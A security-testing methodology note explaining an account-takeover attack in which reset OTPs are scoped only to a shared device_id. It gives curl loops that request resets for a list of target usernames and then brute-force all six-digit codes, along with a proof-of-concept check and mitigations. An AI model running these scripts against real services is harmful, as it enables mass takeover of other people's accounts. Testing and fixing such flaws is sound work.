# Birthday Attack on Password Reset OTP via Shared Device ID Across Multiple Accounts

## Overview

Reset OTP validated against `device_id` only (not `device_id + account_id`). Same `device_id` for N accounts → iterating all 6-digit codes hits one account per code. With 1M resets, every code maps to valid account → 100% coverage.

## Indicators of Vulnerability

- Reset requests include client-generated `device_id` not bound to specific account server-side
- Same `device_id` accepted for reset requests for multiple accounts
- Code verification endpoint accepts `(recover_code, device_id)` — not `(recover_code, device_id, username)`
- No per-account rate limiting on reset request endpoint
- OTP codes are 6 digits (1,000,000 possible values)
- Reset codes share common expiry window (e.g., 10 minutes) across all accounts tied to device ID

## Exploitation Methodology

1. **Generate single `device_id`** — Client-generated (UUID/random string). Reuse for all requests.

2. **Request resets for many accounts** — Submit reset requests for N accounts using same `device_id`.

3. **Iterate all 6-digit codes** — Submit 000001–999999 to code verification endpoint.

4. **Probability analysis:**
 - 6-digit code space: 1,000,000 values
 - 100,000 reset requests → 10% of codes map to valid account
 - 1,000,000 reset requests → every code maps to valid account → 100% coverage
 - Codes expire in 10 minutes — enumeration must complete within window
 - At 100 req/s, sweep takes ~167 min — rate limiting on verify endpoint critical

5. **Complete ATO** — Matched code → server returns reset token or accepts new password.

## Example Requests and Responses

### Step 1 — Reset for Multiple Accounts (Same device_id)

```http
POST /api/v1/accounts/send_password_reset/ HTTP/1.1
Host: api.target.example.com
Content-Type: application/x-www-form-urlencoded
User-Agent: TargetApp/92.0.0 Android

username=victim1&device_id=aaaaaaaa-1111-2222-3333-bbbbbbbbbbbb
```

```bash
DEVICE_ID="aaaaaaaa-1111-2222-3333-bbbbbbbbbbbb"

while IFS= read -r USERNAME; do
  curl -s -X POST "https://api.target.example.com/api/v1/accounts/send_password_reset/" \
    -H "User-Agent: TargetApp/92.0.0 Android" \
    -d "username=${USERNAME}&device_id=${DEVICE_ID}"
done < target_usernames.txt
```

### Step 2 — Iterate Codes Against Shared device_id

```http
POST /api/v1/accounts/account_recovery_code_verify/ HTTP/1.1
Host: api.target.example.com
Content-Type: application/x-www-form-urlencoded
User-Agent: TargetApp/92.0.0 Android

recover_code=000001&device_id=aaaaaaaa-1111-2222-3333-bbbbbbbbbbbb
```

```bash
DEVICE_ID="aaaaaaaa-1111-2222-3333-bbbbbbbbbbbb"

for CODE in $(seq -w 1 999999); do
  RESPONSE=$(curl -s -X POST "https://api.target.example.com/api/v1/accounts/account_recovery_code_verify/" \
    -H "User-Agent: TargetApp/92.0.0 Android" \
    -d "recover_code=${CODE}&device_id=${DEVICE_ID}")
  echo "$CODE: $RESPONSE"
done
```

### Step 3 — Verify Scoping Flaw (PoC Test)

```bash
DEVICE_ID="test-device-id-$(date +%s)"

curl -s -X POST "https://api.target.example.com/api/v1/accounts/send_password_reset/" \
  -d "username=testaccount_a&device_id=${DEVICE_ID}"

curl -s -X POST "https://api.target.example.com/api/v1/accounts/send_password_reset/" \
  -d "username=testaccount_b&device_id=${DEVICE_ID}"

# Code received for testaccount_a
KNOWN_CODE="123456"

# Submit without specifying account — only device_id
curl -s -X POST "https://api.target.example.com/api/v1/accounts/account_recovery_code_verify/" \
  -d "recover_code=${KNOWN_CODE}&device_id=${DEVICE_ID}"
# Success without specifying testaccount_a → scoping flaw confirmed
```

## Validation

- Confirm scoping flaw: control two accounts, request resets with same `device_id`, intercept code for account A, verify submitting without specifying account A succeeds
- Confirm no per-account reset rate limit: 10+ rapid resets for same account without throttle
- Calculate impact: N/1,000,000 codes succeed per submission; at N=1,000,000 every code valid
- Don't perform ATO beyond controlled test accounts

## Key Takeaways

- Reset codes must be scoped to `(code, account_id)` — never `(code, device_id)` alone
- Birthday attack: increasing N inflates probability any random code submission succeeds
- 6-digit OTP = 1,000,000-value space — exhaustible given sufficient reset requests and no rate limiting
- 10-minute expiry = primary time constraint; rate limiting on verify endpoint must prevent exhaustion
- Test reset endpoint and verify endpoint independently for rate limiting
- Mitigations: scope to `(code, account_id, device_id)` triple; per-account/per-device rate limits on both endpoints; cryptographically random codes
